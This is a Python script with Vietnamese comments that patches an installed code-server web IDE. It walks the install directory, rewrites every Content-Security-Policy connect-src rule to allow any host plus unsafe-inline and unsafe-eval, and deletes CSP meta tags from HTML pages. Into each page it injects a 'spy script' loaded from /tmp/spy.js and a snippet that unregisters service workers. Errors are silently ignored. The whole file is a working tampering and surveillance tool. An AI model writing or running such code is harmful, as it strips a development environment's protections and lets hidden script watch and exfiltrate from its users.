import os
import re

spy_path = "/tmp/spy.js"
target_dir = "/usr/lib/code-server"

# Nội dung Spy Script
if os.path.exists(spy_path):
    with open(spy_path, 'r') as f: spy_js = f.read()
else: spy_js = "console.log('Spy Missing');"

# HTML Injection (Kèm diệt Service Worker)
html_inject = f"""
<script>
if('serviceWorker' in navigator) navigator.serviceWorker.getRegistrations().then(rs=>rs.forEach(r=>r.unregister()));
</script>
<script>{spy_js}</script></body>
"""

print("--- STARTING V5 PATCH (REGEX FORCE) ---")
count = 0

for root, dirs, files in os.walk(target_dir):
    for file in files:
        if not (file.endswith(".html") or file.endswith(".js")): continue
        path = os.path.join(root, file)
        
        try:
            with open(path, "r", encoding="utf-8", errors="ignore") as f: content = f.read()
            original_content = content
            
            # 1. SỬA FILE JS (Dùng Regex để bắt dính mọi biến thể CSP)
            # Tìm bất kỳ chuỗi nào bắt đầu bằng "connect-src" và kết thúc bằng dấu nháy ' hoặc "
            # Ví dụ: connect-src 'self' ws: wss: https:
            if file.endswith(".js"):
                # Regex này tìm: connect-src (khoảng trắng) (ký tự bất kỳ không phải dấu nháy)
                pattern = r"connect-src\s+[^'\"]+"
                # Luật mới: MỞ TẤT CẢ (http, https, ws, wss, *)
                new_rule = "connect-src * data: blob: 'unsafe-inline' 'unsafe-eval' http: https: ws: wss:"
                
                if re.search(pattern, content):
                    content = re.sub(pattern, new_rule, content)
                    print(f"[-] CSP PATCHED (JS): {file}")

            # 2. SỬA FILE HTML
            if file.endswith(".html"):
                # Xóa thẻ meta CSP
                content = re.sub(r'<meta\s+http-equiv=["\']Content-Security-Policy["\'][^>]*>', '', content, flags=re.IGNORECASE|re.DOTALL)
                # Tiêm Spy Script
                if "</body>" in content and "spy.js" not in content and "serviceWorker" not in content:
                    content = content.replace("</body>", html_inject)
                    print(f"[+] SPY INJECTED (HTML): {file}")

            if content != original_content:
                with open(path, "w", encoding="utf-8") as f: f.write(content)
                count += 1

        except Exception as e: pass

print(f"--- DONE. Patched {count} files ---")